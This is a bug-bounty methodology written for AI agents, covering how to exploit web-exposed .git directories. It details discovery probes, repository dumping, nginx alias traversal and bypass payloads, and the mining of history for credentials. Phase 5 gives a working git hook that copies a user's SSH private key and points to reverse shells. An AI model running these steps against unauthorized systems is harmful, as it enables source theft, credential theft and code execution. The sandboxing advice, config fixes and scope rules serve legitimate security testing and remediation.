---
technology: "Exposed .git directories"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: web-platforms
evidence: "18 writeups (see ../internal coverage ledger)"
source: "corpus-mined field methodology (v1.0) + upstream primary-source enrichment 2026-12-02"
last-refresh: 2026-12-02
provenance: "corpus-mined from 18 writeups in the writeup corpus + upstream-verified 2026-11-12: arthaud/git-dumper README (install + invocation), internetwache/GitTools README + source (Finder greps refs/heads in .git/HEAD; Dumper usage + pack-file caveat; Extractor usage), kost/dvcs-ripper README (rip-git.pl -v -u http://example.com/.git/, auto checkout, svn/hg/cvs siblings). Corpus note: every corpus dump used git-dumper; GitTools/dvcs-ripper/githacker have ZERO corpus invocations — named here as upstream alternatives only. Pass 2 extension 2026-11-12: Phase 5 (write side) added from a writeup that walked .git objects through a file-read API and escalated via a post-commit hook (git-scm hooks/--no-verify/--work-tree semantics verified against git-scm.com docs). Pass 3 enrichment 2026-12-02 (FastAPI-standard expansion): added where-the-money-is triage, operator-safety sandboxed-checkout discipline, server-config VULNERABLE/SECURE pairs, noise/scope discipline, a verified CVE quick table, a falsifiable-claims coverage closeout, and a References verification trail. Sources consulted and cited: arthaud/git-dumper README (install syntax `git-dumper URL DIR`, object discovery via packed-refs/index/refs/logs, `git checkout .` final step, Disclaimer — attacker-controlled repo 'could lead to remote code execution on your machine'); git-scm gitformat-pack / git-pack-objects docs (objects/pack/ + .idx, objects/info/packs); GitHub Security blog 'Securing Git: 5 new vulnerabilities' and NVD/Red Hat for CVE-2024-32002 (recursive-clone submodule-symlink hook RCE, fixed 2.45.1/2.44.1/2.43.4/2.42.2/2.41.1/2.40.2/2.39.4) and CVE-2024-32004; NVD/Red Hat/CISA-KEV/dgl.cx for CVE-2025-48384 (submodule path trailing-CR → arbitrary file write + post-checkout hook execution, exploited in the wild, published 2025-07-08, fixed 2.43.7/2.44.4/2.45.4/2.46.4/2.47.3/2.48.2/2.49.1/2.50.1); UK NCSC/Acunetix/Detectify for the nginx off-by-slash alias-traversal mechanism and fix (parent location must end with a directory separator)."
---

Companion page: [[git-exposed|Exposed .git overview]] — what the surface is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Exposed .git Bug Bounty Methodology

**Scope:** discovering and exploiting web-exposed git metadata (and its VCS siblings), reconstructing the repository, and mining it for credentials and code intelligence. **Out of scope:** the vulnerabilities found *in* the dumped source (each belongs to its own unit); git servers as services (gitea/gitlab units).

**Authorization:** presume written permission. Dumping is read-only and low-volume by default (git-dumper throttles), but a full history can be large — scope the fetch, and treat any credentials found as demo-only (never use them outside the program's targets).

## Where the money is (triage priority)

The finding is routine — a 200 on `/.git/HEAD`. The *value* is almost entirely in the archaeology afterward, and it is unevenly distributed. Work this table top-down once a dump lands; stop escalating when you have a reportable secret and a clean PoC.

| Priority | Loot class | Where it lives | Typical severity |
|---|---|---|---|
| 1 | Live credentials in the working tree | `.env`, `config.php`/`settings`, `docker-compose.yml`, private keys as they exist in HEAD | Critical |
| 2 | **Staged-but-uncommitted** secrets | the dumped `index` vs HEAD delta (`git status` → `git diff`) — never even reached the repo the owner audits | Critical |
| 3 | Deleted / rotated secrets in history | old commits, reflog (`logs/HEAD`), deleted blobs still readable | High–Critical |
| 4 | `.git/config` + `.gitmodules` | remote `url =` names internal git host/subdomain; legacy `user`/`password`; submodule URLs extend recon | High |
| 5 | Vulnerability intel from source | "Security Fixes"/dependency-bump commits reveal the pre-fix version and downgrade target | High (chains to the app bug) |
| 6 | Full source for the *actual* app finding | authz logic, upload validation, hardcoded endpoints — the dump's real payload | varies (own unit) |
| 7 | Write primitive into `.git` on-box | writable metadata dir + a `git commit` wrapper → hook execution as a service user | Critical (RCE) |
| 8 | The exposure itself, clean tree | remote source + history disclosure with nothing sensitive inside | Low–Info |

Priorities 1–3 are where the payouts cluster — the index/HEAD gap (priority 2) is the single most under-reported and highest-value check, because those secrets are invisible to anyone reviewing only the committed repo. Priority 7 is a separate, higher-risk surface gated on an on-box primitive (Phase 5). Priority 8 is still reportable on its own.

## Decision tree (one screen)

1. Dir-scan hit on `/.git` or `/.git/HEAD` (or alias-traversal exposure) → Phase 2 (dump).
2. Dump succeeds → `git status` immediately: staged-but-uncommitted changes? → Phase 3 (archaeology).
3. Any commit/config looks interesting → Phase 4 (loot classes).
4. No `.git` → try `.svn/entries`, `.hg/`, source-package zips (Phase 2c).
5. Already on the box → Phase 4d (local `.git/config` read) before anything else.

## Phase 1 — Discovery markers

Directory brute-force with a git-aware wordlist (`/.git/HEAD`, `/.git/config`, `/.git/index`, `/.git/logs/HEAD`):

```text
/.git/HEAD   [Status: 200, Size: 21]        # gate passed — dump will run
/.git/       [Status: 403]                  # expected; directory listing is NOT required
/.git/logs/  [Status: 200]                  # reflog reachable — history beyond HEAD
```

Observed discovery paths: ffuf/feroxbuster/gobuster with SecLists quickhits or common wordlists (301 on `/.git`, seen both in a quickhits fuzz and on a common wordlist); dirb/gobuster finding `/.git/HEAD` on a `/dev` subdir (observed); vhost `dev.`/`blog-dev.` subdomains running the pre-prod copy (two engagements). **Alias off-by-slash**: when nginx `location /assets` aliases into the web root, fuzz `http://example.com/assets../FUZZ` — it exposes `.git`, `.env`, `.dockerignore` at the root (one observed quickhits run found the whole set). Also remember non-HTTP exposure: an SSRF with `file://` reaching `/var/www/app/.git/HEAD` is the same unit, read one file at a time (observed).

**The gate is `HEAD` content, not a directory listing.** Fetch the one file and read the body before you launch a dumper — this is the single confirmation that decides everything downstream:

```bash
curl -s http://example.com/.git/HEAD
# -> ref: refs/heads/main        # gate PASSED — a real git dir, dump will run
# -> <html>...404...</html>      # SPA/404 catch-all echoing 200 — NOT a git dir, do not dump
```

**Decision point:** a 200 whose body is literally `ref: refs/heads/<branch>` (or a 40-char SHA for a detached HEAD) means the object store is reachable and a dumper will succeed. A 200 whose body is HTML is a soft-404 / catch-all route — the wordlist "found" `/.git/HEAD` but there is no repository; abandon it rather than burning a dump run. Confirm with a second marker that must also be git-shaped: `curl -s http://example.com/.git/config` should return an INI block (`[core]`...), not markup.

**Evidence to capture at discovery:** the request line and the raw `HEAD`/`config` bodies (headers + body), with timestamps. Many programs dispute "no directory listing" as "not exposed" — object-file readability is the standard, so a verbatim `ref: refs/heads/...` body plus one readable `objects/xx/...` blob is the proof that pre-empts that argument.

## Phase 2 — Dumping

**git-dumper** (the field standard; pip-installable):

```bash
pip3 install git-dumper
git-dumper http://example.com/.git ./repo          # or: git-dumper.py URL outdir (older clones)
git-dumper http://example.com/assets../.git dump   # alias-traversal URL works as the target
```

Output to read: `Testing ... /.git/HEAD [200]`, per-object `Fetching ... [200]` lines, then `Sanitizing .git/config` and `Running git checkout .` — you land a checked-out working tree.

**Alternatives (upstream-verified, zero observed use — know them, say so in reports):** GitTools (internetwache) three-stage — `gitfinder.py` finds `.git/HEAD` containing `refs/heads`, `Dumper/gitdumper.sh http://target/.git/ dest` fetches without directory listing, `Extractor/extractor.sh repo-dir dest-dir` rebuilds per-commit trees from broken/partial dumps via `git cat-file` (use it when git-dumper's checkout fails); dvcs-ripper `rip-git.pl -v -u http://example.com/.git/` (plus `rip-svn.pl`/`rip-hg.pl` for sibling VCS metadata; runs its own `git checkout -f`). Manual fallback: fetch `HEAD` → `refs/heads/<branch>` → commit object → walk `tree`/`parent` links with `git cat-file` after placing objects under `objects/xx/`; fetch `objects/info/packs` + pack files when history is packed (git-dumper's documented blind spot).

**Offline sources need the same handling**: source-package zips containing `.git` (one observed Docker bundle), backup archives (one observed), GlusterFS/rsync-mounted volumes — unpack, then identical Phase 3.

**Packed history can slip past a loose-object walk.** git-dumper discovers SHAs by analyzing `packed-refs`, `index`, `refs/*` and `logs/*`, then fetches objects by walking commit parents — a mechanism aimed at loose objects under `objects/xx/`. History that has been repacked into `objects/pack/*.pack` is the recurring gap (GitTools documents the same pack-file limitation, and its Extractor exists for it). A short `Fetching` list, or a tree thinner than the commit count implies, is the tell. Request the pack index and fetch the packs by hand:

```bash
curl -s http://example.com/.git/objects/info/packs        # -> "P pack-<sha>.pack" lines
curl -s -O http://example.com/.git/objects/pack/pack-<sha>.idx
curl -s -O http://example.com/.git/objects/pack/pack-<sha>.pack
# drop both into repo/.git/objects/pack/ ; git verifies the .idx against the .pack
git -C repo cat-file --batch-all-objects --batch-check   # confirm the packed objects resolved
```

GitTools' `Extractor` is the fallback when the checkout itself fails on a broken/partial dump: it rebuilds per-commit trees via `git cat-file` rather than trusting `git checkout`.

### Operator safety — a dumped `.git` is attacker-controlled input

**The repository you are dumping is content you do not control, and reconstructing it runs git against it.** git-dumper's own README disclaimer is explicit: if the downloaded repository is controlled by an attacker, "this could lead to remote code execution on your machine." The final step the tool runs is `git checkout .`; dvcs-ripper runs `git checkout -f` automatically. A target that *wants* to burn analysts can plant a booby-trapped `.git` (this is the live, actively-exploited class — see the CVE table): a `.gitmodules` with a submodule path ending in a carriage return writes files outside the tree and fires a `post-checkout` hook (CVE-2025-48384, exploited in the wild), and recursive-clone submodule-symlink tricks run a hook from inside `.git/` (CVE-2024-32002). Precautions, every dump:

```bash
# 1) Dump into a sandbox/container you can throw away — never your host home dir.
# 2) Keep git patched: 2.50.1+ closes CVE-2025-48384; 2.45.1+ closes CVE-2024-32002.
# 3) Inspect BEFORE any checkout or submodule operation:
ls -la repo/.git/hooks/                                    # any non-.sample hook = planted
cat repo/.gitmodules 2>/dev/null | cat -A                  # '^M$' / trailing CR = CVE-2025-48384 bait
# 4) Never recurse submodules on an untrusted dump:
git -C repo config submodule.recurse false
# 5) If you must re-checkout, neutralize hooks explicitly:
git -c core.hooksPath=/dev/null -C repo checkout -- .
```

**Decision point:** if `.gitmodules` exists and points off-scope or carries control characters, do not run `git submodule update` — read the submodule URLs as recon intel only (Phase 4) and stop. The submodule URL naming an internal host is the finding; fetching it is a separate authorization question and a separate RCE risk.

## Phase 3 — Reconstruction and commit archaeology

```bash
cd repo && git status            # FIRST: staged-but-uncommitted delta
git restore --staged . && git diff    # print the staged hunks (observed dumps carried credentials here)
git log --all --oneline          # full history incl. other refs
git show <sha>                   # inspect a named commit
git diff <sha>                   # what a "Security Fixes" commit changed
git reflog; git stash list       # reflog/dangling history if logs/ was fetched
```

Observed archaeology patterns, in value order:

1. **Staged-not-committed changes** — the server snapshot's index holds edits the developer staged but never committed; `git status` shows `new file:`/`modified:` lines and the diff carries the freshest secrets (one observed dump: a modified auth test file + new Dockerfile staged, diff contained working credentials).
2. **Named-commit diffs** — commits titled "Security Fixes", "remove keys", "update deps" are the author labeling the vulnerable version for you: `git diff` that commit to learn the pre-fix code and downgrade-target (one observed dump: one-line mysqljs version bump → the exploitable old version confirmed).
3. **Deleted-file recovery** — anything in history but absent from HEAD (`git log --all --diff-filter=D --summary`) — old configs, keys, `.env` variants — is still fully readable from its blob.
4. **Reflog/branches** — `logs/HEAD` fetched by the dumper exposes rebase/wiped history; `--all` covers leftover branches (wip, hotfix, revert-* names are triage shortcuts).

**Evidence to capture here:** the exact locator for every secret — file path, commit SHA (`git show`'s header line), and whether it was **staged-vs-committed** (priority 2 in the triage table deserves an explicit callout, since it proves the secret leaked outside the repo the owner audits). Record the command that surfaced it (`git diff <sha>`, `git log --all --diff-filter=D --summary`) so the triager can reproduce from the dump without you re-sending anything. Redact the secret value itself in the report.

## Phase 4 — Loot classes

- **`.git/config` (always read it first)** — `[remote "origin"] url =` names the internal git host/subdomain (one observed chain: a `gitea.example.com` reference turned into the privesc path); inline `user`/`password` fields or credential-embedded URLs are direct secrets. Also `.gitmodules` — submodule URLs extend recon to sibling repositories.
- **App config files in the tree** — `.env` (one observed tree: `APP_KEY=base64:...`, `APP_DEBUG=true`), CMS configuration files with DB credentials (the app units' `wp-config`-class files), private keys, `docker-compose.yml` with passwords.
- **Code intelligence** — full source enables the *actual* finding: dependency downgrade targets (observed: mysqljs SQLi), authz logic (review servlet filters/route guards), upload validation, hardcoded internal endpoints (one dumped dev-service source carried a hardcoded command password).
- **Post-shell variant** — no dump needed: `cat /var/www/app/.git/config` for origin/creds (field-observed), or `git log` inside any repo you land next to; distributed packages (one observed bundle) ship `tomcat-users.xml`-class configs *plus* `.git`.

## Phase 5 — The write side: object crafting through file primitives, hook injection

**5.1 Manual object walk when the primitive is a file read, not HTTP.** The dumpers assume `GET /.git/...`; an LFI or SSRF that speaks `file://` reaches the same metadata one file at a time, and the walk has to be done by hand (field-observed with an API-side file read):

```text
file:///var/www/app/.git/HEAD                   → ref: refs/heads/master
file:///var/www/app/.git/refs/heads/master      → <commit sha>
file:///var/www/app/.git/objects/<xx>/<rest>    → zlib-compressed object bytes
```

Assemble the store locally as you fetch: `git init` in a scratch directory, `mkdir .git/objects/<xx>`, then write the raw — still-compressed — object bytes to `.git/objects/<xx>/<rest>` and read them with `git cat-file -p <sha>` to chase the next SHA (commit → tree → subtree → blob). Reverse any transport encoding before writing: APIs that hand you hex or base64 bodies need `xxd -r -p` / `base64 -d` in the pipe, or the "object" you wrote is garbage. The per-object dance is the point — no dumper runs against a file-read primitive, only against HTTP.

**5.2 Hook injection when the primitive is a file write.** Write access to `.git` while the work tree stays locked down is execution-on-commit. Check ACLs first: `getfacl /var/www/app/.git/` — extended permissions routinely grant a service user write to the metadata directory while the checkout itself is root-owned (field-observed). Drop the hook:

```bash
printf '#!/bin/bash\ncat /home/<target-user>/.ssh/id_rsa > /tmp/id_rsa\n' > .git/hooks/post-commit
chmod +x .git/hooks/post-commit
```

Two rules decide which hook and how it fires:

- **`--no-verify` skips `pre-commit` but not `post-commit`.** Wrapper scripts that automate commits often carry the flag precisely to suppress developer hooks — read the wrapper (it usually sits beside the repo in a `scripts/` directory and names the user it commits as) and prefer `post-commit` whenever it is set.
- **A hook only fires when a commit actually happens.** If the tree is clean and you cannot create files in the work tree, stage the change from outside it: `git --work-tree=<any-dir-you-can-write> add -A` pulls foreign files into the index (mirror the wrapper's own `--git-dir`/`--work-tree` invocation), so the next scripted `git commit` runs your hook — as the user the wrapper commits as. SSH-key theft and reverse shells are the same payload away.

Cron- or API-driven `git commit` wrappers ("commit from the deploy", "commited from API") are exactly the privilege boundary this crosses: the wrapper runs as a named service user, and the hook rides it for free.

## The code-level failure modes — VULNERABLE/SECURE

Exposed `.git` is not a bug in git; it is a bug in the *deploy* and the *web-server config*. Knowing the exact failing configuration earns the remediation paragraph in your report and tells you which bypass to try when a half-measure block is in place.

**Web server — serving the metadata directory.** The root cause is a web root that still contains `.git/` plus a server that serves dotfiles.

```nginx
# VULNERABLE — nginx serves every file under root, including .git/*
server {
    root /var/www/app;          # the deploy git-pulled straight into the web root
    location / { try_files $uri $uri/ =404; }
    # no rule denying .git — /.git/HEAD, /.git/config, /.git/objects/* all 200
}

# SECURE — deny the metadata dir outright (return 404 to avoid confirming existence)
server {
    root /var/www/app;
    location ~ /\.git { deny all; return 404; }   # covers .git AND nested paths
    location / { try_files $uri $uri/ =404; }
}
```

A partial block is a bypass target: `location = /.git` (exact-match only) still serves `/.git/HEAD`; a rule matching `/.git/` with a trailing slash can miss `/.git` and case or encoding variants. Probe `//.git/HEAD`, `/.git/./HEAD`, `/%2egit/HEAD`, and the alias off-by-slash (`/assets../.git/HEAD`) when a naive block is present.

```apache
# VULNERABLE — Apache with no dotfile protection on an older default
<Directory /var/www/app>
    Require all granted
</Directory>

# SECURE — Apache 2.4 blocks the whole hidden tree
<DirectoryMatch "^/var/www/app/\.git">
    Require all denied
</DirectoryMatch>
# (Apache 2.4.z+ also ships `RedirectMatch 404 /\.git` snippets; .htaccess FilesMatch
#  only catches files in one dir, not the nested objects/ tree — DirectoryMatch is the fix.)
```

**The deploy — shipping `.git` at all.** The server-config block is a second line of defense; the real fix removes the metadata from the artifact.

```dockerfile
# VULNERABLE — COPY . pulls the whole repo, .git included, into the image/web root
COPY . /var/www/app

# SECURE — .dockerignore excludes it (and build from a clean export, not a live clone)
# .dockerignore:
#   .git
#   .env
#   *.pem
COPY . /var/www/app
```

```bash
# VULNERABLE deploy — rsync/scp mirrors the working dir, .git and all
rsync -a ./ deploy@example.com:/var/www/app/

# SECURE deploy — export a tree with no VCS metadata, or exclude it explicitly
git archive --format=tar HEAD | ssh deploy@example.com 'tar -x -C /var/www/app'
# or: rsync -a --exclude='.git' --exclude='.env' ./ deploy@example.com:/var/www/app/
```

In your remediation section name both layers: *remove `.git` from the deployed artifact (build from `git archive`/a `.dockerignore`), and defense-in-depth deny `/\.git` at the web server.* A config-only fix leaves the next misconfigured vhost exposed; an artifact-only fix leaves a server that would serve any stray dotfile.

## Noise and scope discipline (what NOT to do at volume)

Dumping is read-only, but it is not automatically low-impact, and several reflexes here cross lines:

- **Do not refetch a large packed history blind.** A monorepo's full object store can be gigabytes; `objects/info/packs` tells you the pack count before you commit to it. Fetch what proves the finding (HEAD tree + `config` + the one commit that carries the secret), not the entire history, unless history *is* the finding and the program allows the bandwidth.
- **Do not auto-checkout or recurse submodules on an untrusted dump** — that is the RCE surface (Phase 2 operator safety). Inspect first; recurse never, on content you do not control.
- **Do not fetch submodule / remote URLs you discover.** `.git/config` and `.gitmodules` naming `git.internal.example.com` is recon intel; reaching it is a new target, a new authorization question, and frequently out of scope. Report the reference; do not pivot without sign-off.
- **Do not use found credentials outside the program's targets.** Verify a secret is live only against in-scope hosts, single-request, and never against third-party services whose creds happen to be in the tree (SMTP providers, cloud APIs, payment keys) — those belong to someone who did not authorize you.
- **Do not brute-force object SHAs or walk `logs/` at flood volume.** The reflog and refs give you the history; there is no need to spray the object namespace. One well-targeted walk beats a scanner hammering `objects/`.
- **Credentials are demo-only.** Prove access with the least that demonstrates it (a `whoami`, a single authenticated 200), redact the secret in the report, and rotate-recommend rather than exercising it.

## Disclosure notes

- The exposure itself is the reportable finding even if the tree is clean: remote source + history disclosure, rated by what the history held (credentials = critical; clean marketing site = low/informational).
- Document the gate evidence (the 200s on `.git/HEAD` et al.) — many programs dispute "no listing" as "not exposed"; object-file readability is the standard.
- Credentials found: report location (file, commit SHA, staged-vs-committed) and verify only within scope; staged-but-uncommitted secrets deserve explicit callout (they never even reached the repo the owner thinks they audited).

## Appendix A — Tool mapping (prose)

- **git-dumper** (arthaud; pip `git-dumper`) — field-default dumper: walks HEAD→objects, sanitizes config, auto-checkout.
- **GitTools** (internetwache; Finder/Dumper/Extractor) — finder + dumper + broken-repo extractor for pack-file cases.
- **dvcs-ripper** (kost) — perl ripper for git and the sibling VCS dirs (svn/hg/bzr/cvs).
- **git itself** — `status`, `restore --staged`, `diff`, `log --all`, `show`, `reflog`, `cat-file` — where the actual value is extracted.
- **ffuf / feroxbuster / gobuster / dirb** — discovery with git-path wordlists; remember the `assets../` alias-traversal fuzz pattern.
- **curl/wget** — manual object fetching and the `file://` SSRF variant.
- **xxd / base64** — reversing transport encodings (hex, base64 response bodies) when walking objects through a file-read API (Phase 5).
- **jd-gui-class decompilers** — when the dumped source is a Java build (see the tomcat unit's registry-exfil pattern).

## Known-bad versions — CVE quick table (verified)

Exposed `.git` is a misconfiguration class, not a software CVE — but the *act of reconstructing an attacker-controlled repository* has a live, current-year CVE surface aimed at **you**, the operator, and one that matters when you report the exposure's blast radius. Patch your own git before any checkout; these are why "dump into a sandbox" (Phase 2) is not paranoia.

| Component | CVE | Problem (operator's view) | Fixed |
|---|---|---|---|
| git (clone/checkout) | **CVE-2025-48384** | Submodule path with a **trailing carriage return**: the CR is dropped on write-back so the checkout lands outside the intended path → arbitrary file write and a fired `post-checkout` hook when you recurse an untrusted dump. **Exploited in the wild (CISA KEV)**, published 2025-07-08. | 2.43.7 / 2.44.4 / 2.45.4 / 2.46.4 / 2.47.3 / 2.48.2 / 2.49.1 / 2.50.1 |
| git (recursive clone) | CVE-2024-32002 | Submodule + symlink on case-insensitive filesystems (Windows/macOS) makes git write a hook into `.git/` and run it during a recursive clone — RCE on the analyst box. | 2.45.1 / 2.44.1 / 2.43.4 / 2.42.2 / 2.41.1 / 2.40.2 / 2.39.4 |
| git (clone, hooks) | CVE-2024-32004 | A crafted repository can execute code when cloned by a victim via config smuggled through the clone; same 2024 batch, same mitigation. | same batch as CVE-2024-32002 |
| nginx (config) | (no CVE — config class) | Off-by-slash `alias` traversal: `location /assets` + `alias /path/;` lets `/assets../.git/HEAD` climb to the web root. Fix is config-only: the parent location must end with a directory separator. | n/a (fix the config) |

Weighting note: CVE-2025-48384 is the one to carry into the current year — it is actively exploited and the mitigation (patched git + no-recurse on untrusted content) is exactly the Phase 2 discipline. The 2024 git rows are one-line context: same defense, older. None of these are bugs *in the target*; they are why the dumping workflow itself needs a sandbox. There is no CVE that makes a web server serve `.git` — that is always a deploy/config defect (see the VULNERABLE/SECURE pairs above).

## Coverage closeout — falsifiable claims

Know when you are done and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the exact requests, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The metadata directory is remotely readable | `/.git/HEAD` and `/.git/config` return non-git bodies (HTML/404) on every host, vhost, and dev subdomain enumerated — and the alias off-by-slash variants too |
| The object store reconstructs despite a 403 on the directory | object files (`/.git/objects/xx/...`) and `index`/`packed-refs` are not served even when `HEAD` is — the 403 is a real block, not just a listing suppression |
| History holds secrets absent from HEAD | `git log --all`, reflog, and `--diff-filter=D` surface no credentials, keys, or `.env` variants in any reachable commit or dangling object |
| The index disagrees with HEAD (staged secrets) | `git status` on the dump is clean — no staged-but-uncommitted delta carrying fresher secrets |
| `.git/config`/`.gitmodules` leak internal hosts or push creds | `config` carries no credentialed remote URL and names no internal host/subdomain beyond program scope |
| A packed history was silently truncated | `objects/info/packs` is empty or every listed pack was fetched and resolved (`cat-file --batch-check` clean) — the thin tree is the real tree, not a pack blind spot |
| On-box: `.git` is writable and a commit wrapper exists | metadata dir is not service-user-writable (`getfacl`), or no scheduled/API `git commit` runs that a hook could ride (Phase 5) |

Two claims you usually cannot close from outside, and should name as residual risk rather than pretend to have cleared: whether a *packed* history you only sampled hides a secret in an unfetched pack, and whether a third-party credential found in the tree is live (verifying it is out of scope by definition). State the boundary; do not force the test.

## References

Primary sources consulted for this methodology's load-bearing claims (tool behavior, git semantics, version gates). CVE rows are gated on the vendor/NVD advisory, not on blog summaries.

- git-dumper (arthaud) — install (`git-dumper URL DIR`), object discovery via `packed-refs`/`index`/`refs`/`logs`, final `git checkout .`, and the Disclaimer on attacker-controlled repos: https://github.com/arthaud/git-dumper
- GitTools (internetwache) — Finder/Dumper/Extractor split and the broken-dump `cat-file` rebuild: https://github.com/internetwache/GitTools
- dvcs-ripper (kost) — `rip-git.pl -u http://target/.git/` plus svn/hg/bzr/cvs siblings, auto `git checkout -f`: https://github.com/kost/dvcs-ripper
- git-scm — git hooks (`post-commit`/`post-checkout`, `--no-verify`), `--git-dir`/`--work-tree` semantics: https://git-scm.com/docs/githooks
- git-scm — pack format and `objects/info/packs` / `objects/pack/*.{idx,pack}`: https://git-scm.com/docs/gitformat-pack
- GitHub Security — "Securing Git: Addressing 5 new vulnerabilities" (CVE-2024-32002/32004 clone-time RCE class): https://github.blog/open-source/git/securing-git-addressing-5-new-vulnerabilities/
- NVD, CVE-2024-32002 (recursive-clone submodule-symlink hook RCE): https://nvd.nist.gov/vuln/detail/CVE-2024-32002
- NVD, CVE-2025-48384 (submodule trailing-CR → file write + post-checkout hook; CISA KEV): https://nvd.nist.gov/vuln/detail/CVE-2025-48384
- Red Hat security tracker, CVE-2025-48384 (config-integrity analysis, fixed-version list): https://access.redhat.com/security/cve/CVE-2025-48384
- dgl.cx, CVE-2025-48384 technical write-up (the carriage-return mechanism): https://dgl.cx/2025/07/git-clone-submodule-cve-2025-48384
- UK NCSC / government guidance on the nginx off-by-slash alias fix (parent location must end with a separator): https://www.security.gov.uk/
- Acunetix, path traversal via misconfigured nginx alias: https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/
